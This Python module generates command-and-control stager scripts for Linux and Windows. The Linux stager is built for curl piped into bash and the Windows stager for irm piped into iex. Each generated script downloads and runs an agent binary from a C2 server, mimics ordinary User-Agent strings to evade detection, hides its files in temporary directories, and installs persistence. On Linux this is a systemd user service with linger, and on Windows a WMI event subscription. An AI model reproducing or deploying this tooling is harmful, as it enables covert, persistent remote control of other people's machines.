"""
Universal stager bootstrap templates.
Linux: curl | bash with embedded certs (base64), TLS, header auth, User-Agent mimic.
Windows: irm | iex (PowerShell) with embedded certs, User-Agent mimic.
"""
import base64
import secrets
import textwrap
from typing import Dict


# Common User-Agent strings to mimic legitimate traffic
USER_AGENTS = {
    "linux_curl": "curl/8.5.0",
    "linux_wget": "Wget/1.21.4",
    "linux_firefox": "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "windows_powershell": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "windows_iex": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
}


def generate_linux_stager(
    server_host: str,
    server_port: int,
    cert_pem: str,
    key_pem: str,
    ca_pem: str,
    token: str = "",
    use_tls: bool = False,
    user_agent: str = "linux_curl",
) -> str:
    """Generate universal Linux stager (curl | bash ready)."""
    # Embed certs as base64
    cert_b64 = base64.b64encode(cert_pem.encode()).decode()
    key_b64 = base64.b64encode(key_pem.encode()).decode()
    ca_b64 = base64.b64encode(ca_pem.encode()).decode()

    scheme = "https" if use_tls else "http"
    agent_url = f"{scheme}://{server_host}:{server_port}/agent/linux"
    ua = USER_AGENTS.get(user_agent, USER_AGENTS["linux_curl"])
    auth_header = f'-H "Authorization: Bearer {token}" -H "User-Agent: {ua}"' if token else f'-H "User-Agent: {ua}"'
    wget_header = f'--header="Authorization: Bearer {token}" --header="User-Agent: {ua}"' if token else f'--header="User-Agent: {ua}"'

    return f'''#!/bin/bash
# C2 Universal Linux Stager - Auto-generated
# Token: {token or "none"} (one-time use)
# Server: {server_host}:{server_port}
# User-Agent: {ua}

set -euo pipefail
C2_HOST="{server_host}"
C2_PORT={server_port}
TOKEN="{token}"
SCHEME="{scheme}"
INSTALL_DIR="/tmp/.c2_$(openssl rand -hex 4 2>/dev/null || cat /dev/urandom | tr -dc 'a-f0-9' | head -c 8)"
mkdir -p "$INSTALL_DIR"

# Decode embedded certificates
echo "{ca_b64}" | base64 -d > "$INSTALL_DIR/ca.pem"
echo "{cert_b64}" | base64 -d > "$INSTALL_DIR/cert.pem"
echo "{key_b64}" | base64 -d > "$INSTALL_DIR/key.pem"

# Write agent config
cat > "$INSTALL_DIR/agent_config.json" <<'EOF'
{{
    "server_host": "$C2_HOST",
    "server_port": $C2_PORT,
    "cert_pem": "$(cat $INSTALL_DIR/cert.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')",
    "key_pem": "$(cat $INSTALL_DIR/key.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')",
    "ca_pem": "$(cat $INSTALL_DIR/ca.pem | sed ':a;N;$!ba;s/\\n/\\\\n/g')"
}}
EOF

# Download agent binary (compiled) with User-Agent mimicry
curl -sL {auth_header} "{agent_url}" -o "$INSTALL_DIR/agent" 2>/dev/null || \\
wget -q {wget_header} "{agent_url}" -O "$INSTALL_DIR/agent" 2>/dev/null

if [ ! -f "$INSTALL_DIR/agent" ]; then
    echo "[!] Failed to download agent"
    exit 1
fi

chmod +x "$INSTALL_DIR/agent"

# Persistence: systemd --user with linger
mkdir -p ~/.config/systemd/user
cat > ~/.config/systemd/user/c2-agent.service <<SVC
[Unit]
Description=C2 Agent
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=$INSTALL_DIR/agent
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
SVC

loginctl enable-linger "$USER" 2>/dev/null
systemctl --user daemon-reload 2>/dev/null
systemctl --user enable c2-agent.service 2>/dev/null
systemctl --user start c2-agent.service 2>/dev/null

# Run agent
cd "$INSTALL_DIR"
nohup "$INSTALL_DIR/agent" > /dev/null 2>&1 &
echo "[+] Agent started (PID: $!)"
'''


def generate_windows_stager(
    server_host: str,
    server_port: int,
    cert_pem: str,
    key_pem: str,
    ca_pem: str,
    token: str = "",
    use_tls: bool = False,
    user_agent: str = "windows_iex",
) -> str:
    """Generate universal Windows stager (irm | iex ready)."""
    cert_b64 = base64.b64encode(cert_pem.encode()).decode()
    key_b64 = base64.b64encode(key_pem.encode()).decode()
    ca_b64 = base64.b64encode(ca_pem.encode()).decode()

    scheme = "https" if use_tls else "http"
    agent_url = f"{scheme}://{server_host}:{server_port}/agent/win"
    ua = USER_AGENTS.get(user_agent, USER_AGENTS["windows_iex"])
    auth_header = f'-Headers @{{"Authorization"="Bearer {token}"; "User-Agent"="{ua}"}}' if token else f'-Headers @{{"User-Agent"="{ua}"}}'

    return f'''# C2 Universal Windows Stager - Auto-generated
# Token: {token or "none"} (one-time use)
# Server: {server_host}:{server_port}
# User-Agent: {ua}

$C2_HOST = "{server_host}"
$C2_PORT = {server_port}
$TOKEN = "{token}"
$SCHEME = "{scheme}"

$INSTALL_DIR = "$env:TEMP\\c2_$(New-Guid).ToString().Substring(0,8)"
New-Item -ItemType Directory -Force -Path $INSTALL_DIR | Out-Null

# Decode embedded certificates
[IO.File]::WriteAllBytes("$INSTALL_DIR\\ca.pem", [Convert]::FromBase64String("{ca_b64}"))
[IO.File]::WriteAllBytes("$INSTALL_DIR\\cert.pem", [Convert]::FromBase64String("{cert_b64}"))
[IO.File]::WriteAllBytes("$INSTALL_DIR\\key.pem", [Convert]::FromBase64String("{key_b64}"))

# Write agent config
$config = @{{
    server_host = $C2_HOST
    server_port = $C2_PORT
    cert_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\cert.pem")
    key_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\key.pem")
    ca_pem = [IO.File]::ReadAllText("$INSTALL_DIR\\ca.pem")
}}
$config | ConvertTo-Json -Depth 5 | Out-File "$INSTALL_DIR\\agent_config.json"

# Download agent binary (compiled) with User-Agent mimicry
$wc = New-Object System.Net.WebClient
{auth_header}
$wc.DownloadFile("{agent_url}", "$INSTALL_DIR\\agent.exe")

if (-not (Test-Path "$INSTALL_DIR\\agent.exe")) {{
    Write-Error "[!] Failed to download agent"
    exit 1
}}

# Persistence: WMI Event Subscription
$action = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{{
    Name = 'C2AgentConsumer';
    CommandLineTemplate = '"$INSTALL_DIR\\agent.exe"';
    RunInteractively = $false;
}}
$trigger = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{{
    Name = 'C2AgentFilter';
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Second = 0";
    QueryLanguage = 'WQL';
}}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{{
    Filter = $trigger;
    Consumer = $action;
}}

# Run agent
Start-Process -FilePath "$INSTALL_DIR\\agent.exe" -WindowStyle Hidden -WorkingDirectory $INSTALL_DIR
Write-Host "[+] Agent started"
'''


def generate_token() -> str:
    """Generate a one-time use token."""
    return secrets.token_urlsafe(16)